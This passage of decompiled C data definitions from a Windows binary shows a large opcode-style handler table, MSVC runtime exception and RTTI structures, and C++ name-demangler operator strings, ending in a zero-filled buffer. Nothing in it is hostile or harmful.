  {(void *)sub_42a800},
  {123, 34, 16},
  {(void *)sub_42a800},
  {124, 34, 16},
  {(void *)sub_42a800},
  {125, 34, 16},
  {(void *)sub_42a800},
  {126, 34, 16},
  {(void *)sub_42a800},
  {127, 34, 16},
  {(void *)sub_42a800},
  {128, 51, 1, 1},
  {(void *)sub_42a5c0},
  {129, 70, 1, 4},
  {(void *)sub_42a5c0},
  {130, 34},
  {(void *)sub_42a5c0},
  {131, 51, 1, 1},
  {(void *)sub_42a5c0},
  {132, 34, 1},
  {(void *)sub_42a5c0},
  {133, 34, 1},
  {(void *)sub_42a5c0},
  {134, 34, 1},
  {(void *)sub_42a5c0},
  {135, 34, 1},
  {(void *)sub_42a5c0},
  {136, 34, 1},
  {(void *)sub_42a5c0},
  {137, 34, 1},
  {(void *)sub_42a5c0},
  {138, 34, 1},
  {(void *)sub_42a5c0},
  {139, 34, 1},
  {(void *)sub_42a5c0},
  {140, 34, 1},
  {(void *)sub_42a5c0},
  {141, 34, 1},
  {(void *)sub_42a5c0},
  {142, 34, 1},
  {(void *)sub_42a5c0},
  {143, 34, 1},
  {(void *)sub_42a5c0},
  {144, 17},
  {(void *)sub_42a5c0},
  {145, 17},
  {(void *)sub_42a5c0},
  {146, 17},
  {(void *)sub_42a5c0},
  {147, 17},
  {(void *)sub_42a5c0},
  {148, 17},
  {(void *)sub_42a5c0},
  {149, 17},
  {(void *)sub_42a5c0},
  {150, 17},
  {(void *)sub_42a5c0},
  {151, 17},
  {(void *)sub_42a5c0},
  {152, 17},
  {(void *)sub_42a5c0},
  {153, 17},
  {(void *)sub_42a5c0},
  {154, 87, 0, 16},
  {(void *)sub_42a5c0},
  {155, 17},
  {(void *)sub_42a5c0},
  {156, 17},
  {(void *)sub_42a5c0},
  {157, 17},
  {(void *)sub_42a5c0},
  {158, 17},
  {(void *)sub_42a5c0},
  {159, 17},
  {(void *)sub_42a5c0},
  {160, 53, 0, 32},
  {(void *)sub_42a5c0},
  {161, 53, 0, 32},
  {(void *)sub_42a5c0},
  {162, 53, 0, 32},
  {(void *)sub_42a5c0},
  {163, 53, 0, 32},
  {(void *)sub_42a5c0},
  {164, 17},
  {(void *)sub_42a5c0},
  {165, 17},
  {(void *)sub_42a5c0},
  {166, 17},
  {(void *)sub_42a5c0},
  {167, 17},
  {(void *)sub_42a5c0},
  {168, 34},
  {(void *)sub_42a5c0},
  {169, 53},
  {(void *)sub_42a5c0},
  {170, 17},
  {(void *)sub_42a5c0},
  {171, 17},
  {(void *)sub_42a5c0},
  {172, 17},
  {(void *)sub_42a5c0},
  {173, 17},
  {(void *)sub_42a5c0},
  {174, 17},
  {(void *)sub_42a5c0},
  {175, 17},
  {(void *)sub_42a5c0},
  {176, 34},
  {(void *)sub_42a5c0},
  {177, 34},
  {(void *)sub_42a5c0},
  {178, 34},
  {(void *)sub_42a5c0},
  {179, 34},
  {(void *)sub_42a5c0},
  {180, 34},
  {(void *)sub_42a5c0},
  {181, 34},
  {(void *)sub_42a5c0},
  {182, 34},
  {(void *)sub_42a5c0},
  {183, 34},
  {(void *)sub_42a5c0},
  {184, 53, 0, 128},
  {(void *)sub_42a5c0},
  {185, 53},
  {(void *)sub_42a5c0},
  {186, 53},
  {(void *)sub_42a5c0},
  {187, 53},
  {(void *)sub_42a5c0},
  {188, 53},
  {(void *)sub_42a5c0},
  {189, 53},
  {(void *)sub_42a5c0},
  {190, 53},
  {(void *)sub_42a5c0},
  {191, 53},
  {(void *)sub_42a5c0},
  {192, 51, 1, 1},
  {(void *)sub_42a5c0},
  {193, 51, 1, 1},
  {(void *)sub_42a5c0},
  {194, 51},
  {(void *)sub_42a5c0},
  {195, 17},
  {(void *)sub_42a5c0},
  {196, 34, 1},
  {(void *)sub_42a5c0},
  {197, 34, 1},
  {(void *)sub_42a5c0},
  {198, 51, 1, 1},
  {(void *)sub_42a5c0},
  {199, 70, 1, 4},
  {(void *)sub_42a5c0},
  {200, 68},
  {(void *)sub_42a5c0},
  {201, 17},
  {(void *)sub_42a5c0},
  {202, 51, 0, 16},
  {(void *)sub_42a5c0},
  {203, 17, 0, 16},
  {(void *)sub_42a5c0},
  {204, 17, 0, 16},
  {(void *)sub_42a5c0},
  {205, 34, 0, 16},
  {(void *)sub_42a5c0},
  {206, 17, 0, 16},
  {(void *)sub_42a5c0},
  {207, 17, 0, 16},
  {(void *)sub_42a5c0},
  {208, 34, 1},
  {(void *)sub_42a5c0},
  {209, 34, 1},
  {(void *)sub_42a5c0},
  {210, 34, 1},
  {(void *)sub_42a5c0},
  {211, 34, 1},
  {(void *)sub_42a5c0},
  {212, 34},
  {(void *)sub_42a5c0},
  {213, 34},
  {(void *)sub_42a5c0},
  {214, 17},
  {(void *)sub_42a920},
  {215, 17},
  {(void *)sub_42a5c0},
  {216, 34, 1},
  {(void *)sub_42a5c0},
  {217, 34, 1},
  {(void *)sub_42a5c0},
  {218, 34, 1},
  {(void *)sub_42a5c0},
  {219, 34, 1},
  {(void *)sub_42a5c0},
  {220, 34, 1},
  {(void *)sub_42a5c0},
  {221, 34, 1},
  {(void *)sub_42a5c0},
  {222, 34, 1},
  {(void *)sub_42a5c0},
  {223, 34, 1},
  {(void *)sub_42a5c0},
  {224, 34, 16, 64},
  {(void *)sub_42a5c0},
  {225, 34, 16, 64},
  {(void *)sub_42a5c0},
  {226, 34, 16, 64},
  {(void *)sub_42a5c0},
  {227, 34, 16},
  {(void *)sub_42a800},
  {228, 34},
  {(void *)sub_42a5c0},
  {229, 34},
  {(void *)sub_42a5c0},
  {230, 34},
  {(void *)sub_42a5c0},
  {231, 34},
  {(void *)sub_42a5c0},
  {232, 53, 16},
  {(void *)sub_42a5c0},
  {233, 53, 16},
  {(void *)sub_42a5c0},
  {234, 87, 0, 16},
  {(void *)sub_42a5c0},
  {235, 34, 16},
  {(void *)sub_42a800},
  {236, 17},
  {(void *)sub_42a5c0},
  {237, 17},
  {(void *)sub_42a5c0},
  {238, 17},
  {(void *)sub_42a5c0},
  {239, 17},
  {(void *)sub_42a5c0},
  {240, 17},
  {(void *)sub_42a7a0},
  {241, 17},
  {(void *)sub_42a920},
  {242, 17},
  {(void *)sub_42a7a0},
  {243, 17},
  {(void *)sub_42a7a0},
  {244, 17},
  {(void *)sub_42a5c0},
  {245, 17},
  {(void *)sub_42a5c0},
  {246},
  {(void *)sub_42aa00},
  {247},
  {(void *)sub_42aa70},
  {248, 17},
  {(void *)sub_42a5c0},
  {249, 17},
  {(void *)sub_42a5c0},
  {250, 17},
  {(void *)sub_42a5c0},
  {251, 17},
  {(void *)sub_42a5c0},
  {252, 17},
  {(void *)sub_42a5c0},
  {253, 17},
  {(void *)sub_42a5c0},
  {254, 34, 1},
  {(void *)sub_42a5c0},
  {255},
  {(void *)sub_42aae0},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 34, 1},
  {(void *)sub_42a5c0},
  {1, 34, 1},
  {(void *)sub_42a5c0},
  {2, 34, 1},
  {(void *)sub_42a5c0},
  {3, 34, 1},
  {(void *)sub_42a5c0},
  {4, 17},
  {(void *)sub_42a920},
  {5, 17},
  {(void *)sub_42a920},
  {6, 34},
  {(void *)sub_42a5c0},
  {7, 17},
  {(void *)sub_42a920},
  {8, 34},
  {(void *)sub_42a5c0},
  {9, 34},
  {(void *)sub_42a5c0},
  {10, 17},
  {(void *)sub_42a920},
  {11, 34},
  {(void *)sub_42a5c0},
  {12, 17},
  {(void *)sub_42a920},
  {13, 34, 1},
  {(void *)sub_42a5c0},
  {14, 34},
  {(void *)sub_42a5c0},
  {15, 51, 2},
  {(void *)sub_42a5c0},
  {16, 34, 1},
  {(void *)sub_42a5c0},
  {17, 34, 1},
  {(void *)sub_42a5c0},
  {18, 34, 1},
  {(void *)sub_42a5c0},
  {19, 34, 1},
  {(void *)sub_42a5c0},
  {20, 34, 1},
  {(void *)sub_42a5c0},
  {21, 34, 1},
  {(void *)sub_42a5c0},
  {22, 34, 1},
  {(void *)sub_42a5c0},
  {23, 34, 1},
  {(void *)sub_42a5c0},
  {24, 34, 1},
  {(void *)sub_42a5c0},
  {25, 17},
  {(void *)sub_42a920},
  {26, 17},
  {(void *)sub_42a920},
  {27, 17},
  {(void *)sub_42a920},
  {28, 17},
  {(void *)sub_42a920},
  {29, 17},
  {(void *)sub_42a920},
  {30, 17},
  {(void *)sub_42a920},
  {31, 34, 1},
  {(void *)sub_42a5c0},
  {32, 34, 1},
  {(void *)sub_42a5c0},
  {33, 34, 1},
  {(void *)sub_42a5c0},
  {34, 34, 1},
  {(void *)sub_42a5c0},
  {35, 34, 1},
  {(void *)sub_42a5c0},
  {36, 17},
  {(void *)sub_42a920},
  {37, 17},
  {(void *)sub_42a920},
  {38, 17},
  {(void *)sub_42a920},
  {39, 17},
  {(void *)sub_42a920},
  {40, 34, 1},
  {(void *)sub_42a5c0},
  {41, 34, 1},
  {(void *)sub_42a5c0},
  {42, 34, 1},
  {(void *)sub_42a5c0},
  {43, 34, 1},
  {(void *)sub_42a5c0},
  {44, 34, 1},
  {(void *)sub_42a5c0},
  {45, 34, 1},
  {(void *)sub_42a5c0},
  {46, 34, 1},
  {(void *)sub_42a5c0},
  {47, 34, 1},
  {(void *)sub_42a5c0},
  {48, 34},
  {(void *)sub_42a5c0},
  {49, 34},
  {(void *)sub_42a5c0},
  {50, 34},
  {(void *)sub_42a5c0},
  {51, 34},
  {(void *)sub_42a5c0},
  {52, 34},
  {(void *)sub_42a5c0},
  {53, 34},
  {(void *)sub_42a5c0},
  {54, 17},
  {(void *)sub_42a920},
  {55, 17},
  {(void *)sub_42a920},
  {56, 17},
  {(void *)sub_42a920},
  {57, 17},
  {(void *)sub_42a920},
  {58, 17},
  {(void *)sub_42a920},
  {59, 17},
  {(void *)sub_42a920},
  {60, 17},
  {(void *)sub_42a920},
  {61, 17},
  {(void *)sub_42a920},
  {62, 17},
  {(void *)sub_42a920},
  {63, 17},
  {(void *)sub_42a920},
  {64, 34, 1},
  {(void *)sub_42a5c0},
  {65, 34, 1},
  {(void *)sub_42a5c0},
  {66, 34, 1},
  {(void *)sub_42a5c0},
  {67, 34, 1},
  {(void *)sub_42a5c0},
  {68, 34, 1},
  {(void *)sub_42a5c0},
  {69, 34, 1},
  {(void *)sub_42a5c0},
  {70, 34, 1},
  {(void *)sub_42a5c0},
  {71, 34, 1},
  {(void *)sub_42a5c0},
  {72, 34, 1},
  {(void *)sub_42a5c0},
  {73, 34, 1},
  {(void *)sub_42a5c0},
  {74, 34, 1},
  {(void *)sub_42a5c0},
  {75, 34, 1},
  {(void *)sub_42a5c0},
  {76, 34, 1},
  {(void *)sub_42a5c0},
  {77, 34, 1},
  {(void *)sub_42a5c0},
  {78, 34, 1},
  {(void *)sub_42a5c0},
  {79, 34, 1},
  {(void *)sub_42a5c0},
  {80, 34, 1},
  {(void *)sub_42a5c0},
  {81, 34, 1},
  {(void *)sub_42a5c0},
  {82, 34, 1},
  {(void *)sub_42a5c0},
  {83, 34, 1},
  {(void *)sub_42a5c0},
  {84, 34, 1},
  {(void *)sub_42a5c0},
  {85, 34, 1},
  {(void *)sub_42a5c0},
  {86, 34, 1},
  {(void *)sub_42a5c0},
  {87, 34, 1},
  {(void *)sub_42a5c0},
  {88, 34, 1},
  {(void *)sub_42a5c0},
  {89, 34, 1},
  {(void *)sub_42a5c0},
  {90, 34, 1},
  {(void *)sub_42a5c0},
  {91, 34, 1},
  {(void *)sub_42a5c0},
  {92, 34, 1},
  {(void *)sub_42a5c0},
  {93, 34, 1},
  {(void *)sub_42a5c0},
  {94, 34, 1},
  {(void *)sub_42a5c0},
  {95, 34, 1},
  {(void *)sub_42a5c0},
  {96, 34, 1},
  {(void *)sub_42a5c0},
  {97, 34, 1},
  {(void *)sub_42a5c0},
  {98, 34, 1},
  {(void *)sub_42a5c0},
  {99, 34, 1},
  {(void *)sub_42a5c0},
  {100, 34, 1},
  {(void *)sub_42a5c0},
  {101, 34, 1},
  {(void *)sub_42a5c0},
  {102, 34, 1},
  {(void *)sub_42a5c0},
  {103, 34, 1},
  {(void *)sub_42a5c0},
  {104, 34, 1},
  {(void *)sub_42a5c0},
  {105, 34, 1},
  {(void *)sub_42a5c0},
  {106, 34, 1},
  {(void *)sub_42a5c0},
  {107, 34, 1},
  {(void *)sub_42a5c0},
  {108, 34, 1},
  {(void *)sub_42a5c0},
  {109, 34, 1},
  {(void *)sub_42a5c0},
  {110, 34, 1},
  {(void *)sub_42a5c0},
  {111, 34, 1},
  {(void *)sub_42a5c0},
  {112, 51, 1, 1},
  {(void *)sub_42a5c0},
  {113, 51, 1, 1},
  {(void *)sub_42a5c0},
  {114, 51, 1, 1},
  {(void *)sub_42a5c0},
  {115, 51, 1, 1},
  {(void *)sub_42a5c0},
  {116, 34, 1},
  {(void *)sub_42a5c0},
  {117, 34, 1},
  {(void *)sub_42a5c0},
  {118, 34, 1},
  {(void *)sub_42a5c0},
  {119, 34},
  {(void *)sub_42a5c0},
  {120, 17},
  {(void *)sub_42a920},
  {121, 17},
  {(void *)sub_42a920},
  {122, 17},
  {(void *)sub_42a920},
  {123, 17},
  {(void *)sub_42a920},
  {124, 17},
  {(void *)sub_42a920},
  {125, 17},
  {(void *)sub_42a920},
  {126, 34, 1},
  {(void *)sub_42a5c0},
  {127, 34, 1},
  {(void *)sub_42a5c0},
  {128, 53, 16},
  {(void *)sub_42a5c0},
  {129, 53, 16},
  {(void *)sub_42a5c0},
  {130, 53, 16},
  {(void *)sub_42a5c0},
  {131, 53, 16},
  {(void *)sub_42a5c0},
  {132, 53, 16},
  {(void *)sub_42a5c0},
  {133, 53, 16},
  {(void *)sub_42a5c0},
  {134, 53, 16},
  {(void *)sub_42a5c0},
  {135, 53, 16},
  {(void *)sub_42a5c0},
  {136, 53, 16},
  {(void *)sub_42a5c0},
  {137, 53, 16},
  {(void *)sub_42a5c0},
  {138, 53, 16},
  {(void *)sub_42a5c0},
  {139, 53, 16},
  {(void *)sub_42a5c0},
  {140, 53, 16},
  {(void *)sub_42a5c0},
  {141, 53, 16},
  {(void *)sub_42a5c0},
  {142, 53, 16},
  {(void *)sub_42a5c0},
  {143, 53, 16},
  {(void *)sub_42a5c0},
  {144, 34, 1},
  {(void *)sub_42a5c0},
  {145, 34, 1},
  {(void *)sub_42a5c0},
  {146, 34, 1},
  {(void *)sub_42a5c0},
  {147, 34, 1},
  {(void *)sub_42a5c0},
  {148, 34, 1},
  {(void *)sub_42a5c0},
  {149, 34, 1},
  {(void *)sub_42a5c0},
  {150, 34, 1},
  {(void *)sub_42a5c0},
  {151, 34, 1},
  {(void *)sub_42a5c0},
  {152, 34, 1},
  {(void *)sub_42a5c0},
  {153, 34, 1},
  {(void *)sub_42a5c0},
  {154, 34, 1},
  {(void *)sub_42a5c0},
  {155, 34, 1},
  {(void *)sub_42a5c0},
  {156, 34, 1},
  {(void *)sub_42a5c0},
  {157, 34, 1},
  {(void *)sub_42a5c0},
  {158, 34, 1},
  {(void *)sub_42a5c0},
  {159, 34, 1},
  {(void *)sub_42a5c0},
  {160, 34},
  {(void *)sub_42a5c0},
  {161, 34},
  {(void *)sub_42a5c0},
  {162, 34},
  {(void *)sub_42a5c0},
  {163, 34, 1},
  {(void *)sub_42a5c0},
  {164, 51, 1, 1},
  {(void *)sub_42a5c0},
  {165, 34, 1},
  {(void *)sub_42a5c0},
  {166, 17},
  {(void *)sub_42a920},
  {167, 17},
  {(void *)sub_42a920},
  {168, 34},
  {(void *)sub_42a5c0},
  {169, 34},
  {(void *)sub_42a5c0},
  {170, 34},
  {(void *)sub_42a5c0},
  {171, 34, 1},
  {(void *)sub_42a5c0},
  {172, 51, 1, 1},
  {(void *)sub_42a5c0},
  {173, 34, 1},
  {(void *)sub_42a5c0},
  {174, 34, 1},
  {(void *)sub_42a5c0},
  {175, 34, 1},
  {(void *)sub_42a5c0},
  {176, 34, 1},
  {(void *)sub_42a5c0},
  {177, 34, 1},
  {(void *)sub_42a5c0},
  {178, 34, 1},
  {(void *)sub_42a5c0},
  {179, 34, 1},
  {(void *)sub_42a5c0},
  {180, 34, 1},
  {(void *)sub_42a5c0},
  {181, 34, 1},
  {(void *)sub_42a5c0},
  {182, 34, 1},
  {(void *)sub_42a5c0},
  {183, 34, 1},
  {(void *)sub_42a5c0},
  {184, 17},
  {(void *)sub_42a920},
  {185, 17},
  {(void *)sub_42a920},
  {186, 51, 1, 1},
  {(void *)sub_42a5c0},
  {187, 34, 1},
  {(void *)sub_42a5c0},
  {188, 34, 1},
  {(void *)sub_42a5c0},
  {189, 34, 1},
  {(void *)sub_42a5c0},
  {190, 34, 1},
  {(void *)sub_42a5c0},
  {191, 34, 1},
  {(void *)sub_42a5c0},
  {192, 34, 1},
  {(void *)sub_42a5c0},
  {193, 34, 1},
  {(void *)sub_42a5c0},
  {194, 34, 1},
  {(void *)sub_42a5c0},
  {195, 34, 1},
  {(void *)sub_42a5c0},
  {196, 51, 1, 1},
  {(void *)sub_42a5c0},
  {197, 51, 1, 1},
  {(void *)sub_42a5c0},
  {198, 51, 1, 1},
  {(void *)sub_42a5c0},
  {199, 34, 1},
  {(void *)sub_42a5c0},
  {200, 34},
  {(void *)sub_42a5c0},
  {201, 34},
  {(void *)sub_42a5c0},
  {202, 34},
  {(void *)sub_42a5c0},
  {203, 34},
  {(void *)sub_42a5c0},
  {204, 34},
  {(void *)sub_42a5c0},
  {205, 34},
  {(void *)sub_42a5c0},
  {206, 34},
  {(void *)sub_42a5c0},
  {207, 34},
  {(void *)sub_42a5c0},
  {208, 17},
  {(void *)sub_42a920},
  {209, 34, 1},
  {(void *)sub_42a5c0},
  {210, 34, 1},
  {(void *)sub_42a5c0},
  {211, 34, 1},
  {(void *)sub_42a5c0},
  {212, 34, 1},
  {(void *)sub_42a5c0},
  {213, 34, 1},
  {(void *)sub_42a5c0},
  {214, 34, 1},
  {(void *)sub_42a5c0},
  {215, 34, 1},
  {(void *)sub_42a5c0},
  {216, 34, 1},
  {(void *)sub_42a5c0},
  {217, 34, 1},
  {(void *)sub_42a5c0},
  {218, 34, 1},
  {(void *)sub_42a5c0},
  {219, 34, 1},
  {(void *)sub_42a5c0},
  {220, 34, 1},
  {(void *)sub_42a5c0},
  {221, 34, 1},
  {(void *)sub_42a5c0},
  {222, 34, 1},
  {(void *)sub_42a5c0},
  {223, 34, 1},
  {(void *)sub_42a5c0},
  {224, 34, 1},
  {(void *)sub_42a5c0},
  {225, 34, 1},
  {(void *)sub_42a5c0},
  {226, 34, 1},
  {(void *)sub_42a5c0},
  {227, 34, 1},
  {(void *)sub_42a5c0},
  {228, 34, 1},
  {(void *)sub_42a5c0},
  {229, 34, 1},
  {(void *)sub_42a5c0},
  {230, 34, 1},
  {(void *)sub_42a5c0},
  {231, 34, 1},
  {(void *)sub_42a5c0},
  {232, 34, 1},
  {(void *)sub_42a5c0},
  {233, 34, 1},
  {(void *)sub_42a5c0},
  {234, 34, 1},
  {(void *)sub_42a5c0},
  {235, 34, 1},
  {(void *)sub_42a5c0},
  {236, 34, 1},
  {(void *)sub_42a5c0},
  {237, 34, 1},
  {(void *)sub_42a5c0},
  {238, 34, 1},
  {(void *)sub_42a5c0},
  {239, 34, 1},
  {(void *)sub_42a5c0},
  {240, 17},
  {(void *)sub_42a920},
  {241, 34, 1},
  {(void *)sub_42a5c0},
  {242, 34, 1},
  {(void *)sub_42a5c0},
  {243, 34, 1},
  {(void *)sub_42a5c0},
  {244, 34, 1},
  {(void *)sub_42a5c0},
  {245, 34, 1},
  {(void *)sub_42a5c0},
  {246, 34, 1},
  {(void *)sub_42a5c0},
  {247, 34, 1},
  {(void *)sub_42a5c0},
  {248, 34, 1},
  {(void *)sub_42a5c0},
  {249, 34, 1},
  {(void *)sub_42a5c0},
  {250, 34, 1},
  {(void *)sub_42a5c0},
  {251, 34, 1},
  {(void *)sub_42a5c0},
  {252, 34, 1},
  {(void *)sub_42a5c0},
  {253, 34, 1},
  {(void *)sub_42a5c0},
  {254, 34, 1},
  {(void *)sub_42a5c0},
  {255, 17},
  {(void *)sub_42a920},
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 17, 36, 0, 0, 0, 0, 0, 0, 17, 36, 0, 0, 0, 0, 0, 0, 17, 36, 0, 0, 0, 0, 0, 0, 17, 36, 0, 0, 0, 0, 0, 0, 
  17, 36, 0, 0, 0, 0, 0, 0, 17, 36, 0, 0, 0, 0, 0, 0, 17, 36, 0, 0, 0, 0, 0, 0, 17, 36, 0, 0, 1, 1, 1, 1, 2, 1, 1, 1, 1, 1, 1, 1, 2, 1, 1, 1, 
  1, 1, 1, 1, 2, 1, 1, 1, 1, 1, 1, 1, 2, 1, 1, 1, 1, 1, 1, 1, 2, 1, 1, 1, 1, 1, 1, 1, 2, 1, 1, 1, 1, 1, 1, 1, 2, 1, 1, 1, 1, 1, 1, 1, 2, 1, 1, 
  1, 4, 4, 4, 4, 5, 4, 4, 4, 4, 4, 4, 4, 5, 4, 4, 4, 4, 4, 4, 4, 5, 4, 4, 4, 4, 4, 4, 4, 5, 4, 4, 4, 4, 4, 4, 4, 5, 4, 4, 4, 4, 4, 4, 4, 5, 4, 
  4, 4, 4, 4, 4, 4, 5, 4, 4, 4, 4, 4, 4, 4, 5, 4, 4, 4, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1},
  {(void *)&byte_44a9e0},
  {(void *)sub_42b2b5, (void *)sub_42b544},
  "bad allocation",
  {(void *)&byte_44aa2c},
  {(void *)sub_42b4c5, (void *)sub_42b544},
  "Unknown exception",
  {(void *)&byte_44aa40, (void *)sub_42b47b, (void *)sub_42b544, (void *)&byte_44aa8c, (void *)sub_42b4a0, (void *)sub_42b544, 
  (void *)&byte_44aad8, (void *)sub_42b456, (void *)sub_42b544},
  {99, 115, 109, 224, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 3, 0, 0, 0, 32, 5, 147, 25},
  {(void *)&byte_44ab28},
  {(void *)sub_42b60f},
  {0},
  {"__based(", "__cdecl", "__pascal", "__stdcall", "__thiscall", "__fastcall", "__vectorcall", "__clrcall", "__eabi", "__ptr64", "__restrict", 
  "__unaligned", "restrict(", (void *)&byte_4438a8, " new", " delete", (void *)&byte_448918, ">>", "<<", (void *)&byte_448924, "==", "!=", "[]", 
  "operator", "->", (void *)&byte_448944, "++", "--", (void *)&byte_448950, (void *)&byte_448954, (void *)&byte_448958, "->*", (void *)&byte_448960, 
  (void *)&byte_448964, (void *)&byte_448968, "<=", (void *)&byte_448970, ">=", (void *)&byte_448978, "()", (void *)&byte_448980, 
  (void *)&byte_448984, (void *)&byte_448988, "&&", "||", "*=", "+=", "-=", "/=", "%=", ">>=", "<<=", "&=", "|=", "^=", "`vftable'", "`vbtable'", 
  "`vcall'", "`typeof'", "`local static guard'", "`string'", "`vbase destructor'", "`vector deleting destructor'", 
  "`default constructor closure'", "`scalar deleting destructor'", "`vector constructor iterator'", "`vector destructor iterator'", 
  "`vector vbase constructor iterator'", "`virtual displacement map'", "`eh vector constructor iterator'", "`eh vector destructor iterator'", 
  "`eh vector vbase constructor iterator'", "`copy constructor closure'", "`udt returning'", "`EH", "`RTTI", "`local vftable'", 
  "`local vftable constructor closure'", " new[]", " delete[]", "`omni callsig'", "`placement delete closure'", "`placement delete[] closure'", 
  "`managed vector constructor iterator'", "`managed vector destructor iterator'", "`eh vector copy constructor iterator'", 
  "`eh vector vbase copy constructor iterator'", "`dynamic initializer for '", "`dynamic atexit destructor for '", 
  "`vector copy constructor iterator'", "`vector vbase copy constructor iterator'", "`managed vector copy constructor iterator'", 
  "`local static thread guard'", (void *)&byte_4438a8, " Type Descriptor'", " Base Class Descriptor at (", " Base Class Array'", 
  " Class Hierarchy Descriptor'", " Complete Object Locator'"},
  "__based(",
};
struct data_448918 data_448918 = {
  {61, 0, 0, 0, 62, 62},
  {60, 60},
  {33, 0, 0, 0, 61, 61, 0, 0, 33, 61},
};
struct data_448944 data_448944 = {
  {42, 0, 0, 0, 43, 43, 0, 0, 45, 45},
  {45},
  {43},
  {38, 0, 0, 0, 45, 62, 42},
  {47},
  {37},
  {60, 0, 0, 0, 60, 61},
  {62, 0, 0, 0, 62, 61},
  {44, 0, 0, 0, 40, 41},
  {126},
  {94},
  {124, 0, 0, 0, 38, 38},
};
struct data_44a9ac data_44a9ac = {
  {(void *)&off_45b74c},
  {0, 0, 0, 0, 0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 64},
  {(char *)&off_44a9ac + 28},
  {0, 0, 0, 0, 0, 0, 0, 0, 1},
  {(char *)&off_44a9ac + 44, (void *)&off_44a9ac},
  {0},
  {0},
  {(void *)&off_45b730, (char *)&byte_44a9e0 + 20},
  {0, 0, 0, 0, 0, 0, 0, 0, 2},
  {(char *)&byte_44a9e0 + 36, (void *)&off_44aa10, (void *)&off_44a9ac},
  {0},
  {(void *)&off_45b730},
  {1, 0, 0, 0, 0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 64},
  {(char *)&byte_44a9e0 + 20},
  {0},
  {(void *)&off_45b74c, (char *)&off_44a9ac + 28},
  {0},
  {(char *)&off_45b74c + 28, (char *)&byte_44aa40 + 20},
  {0, 0, 0, 0, 0, 0, 0, 0, 2},
  {(char *)&byte_44aa40 + 36, (void *)&off_44aa70, (void *)&off_44a9ac},
  {0},
  {(char *)&off_45b74c + 28},
  {1, 0, 0, 0, 0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 64},
  {(char *)&byte_44aa40 + 20},
  {0},
  {(char *)&off_45b74c + 56, (void *)&byte_44aaa0},
  {0, 0, 0, 0, 0, 0, 0, 0, 2},
  {(void *)&off_44aab0},
  {(void *)&off_44aabc, (void *)&off_44a9ac},
  {0},
  {(char *)&off_45b74c + 56},
  {1, 0, 0, 0, 0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 64},
  {(void *)&byte_44aaa0},
  {0},
  {(char *)&off_45b74c + 88, (char *)&byte_44aad8 + 20},
  {0, 0, 0, 0, 0, 0, 0, 0, 3},
  {(char *)&byte_44aad8 + 36, (char *)&byte_44aad8 + 52, (void *)&off_44aabc, (void *)&off_44a9ac},
  {0},
  {(char *)&off_45b74c + 88},
  {2, 0, 0, 0, 0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 64},
  {(char *)&byte_44aad8 + 20},
  {0},
  {(char *)&off_45b74c + 124, (char *)&byte_44ab28 + 20},
  {0, 0, 0, 0, 0, 0, 0, 0, 1},
  {(char *)&byte_44ab28 + 36, (char *)&byte_44ab28 + 44},
  {0},
  {(char *)&off_45b74c + 124},
  {0, 0, 0, 0, 0, 0, 0, 0, 255, 255, 255, 255, 0, 0, 0, 0, 64},
  {(char *)&byte_44ab28 + 20},
};
struct data_44b004 data_44b004 = {
  {0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
  0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 
